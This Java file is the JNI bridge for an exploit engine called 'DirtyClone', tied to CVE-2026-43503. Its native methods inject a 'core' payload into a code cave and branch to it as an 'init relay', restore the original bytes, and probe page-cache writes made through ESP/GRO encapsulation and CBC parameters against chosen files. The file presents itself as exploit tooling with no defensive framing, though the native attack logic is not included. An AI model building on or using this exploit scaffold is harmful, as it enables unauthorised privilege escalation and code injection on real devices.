package com.dirty.clone;

/** JNI bridge for the DirtyClone (CVE-2026-43503) engine. */
public final class Native {
    static {
        System.loadLibrary("dirtyclone");
    }

    private Native() {}

    /** Install the init relay: write the core into a cold cave, branch to it. */
    public static native String nativeGroRelay(
            int encapPort, int senderPort, int spiValue, byte[] core,
            byte[] keyMaterial, int seqStart);

    /** Put the original cave/branch bytes back. */
    public static native String nativeGroRestore(
            int encapPort, int spiValue, int seqStart);

    /** Single-byte probe used to verify the GRO page-cache write. */
    public static native String nativeGroProbe(
            int encapPort, int senderPort, int spiValue,
            String path, int off, int desired, int seq);

    /** Run one encryption-only CBC page-cache write against an app-owned file. */
    public static native String nativeCbcProbe(
            int encapPort, int senderPort, int spiValue, String path, int off, int seq);
}
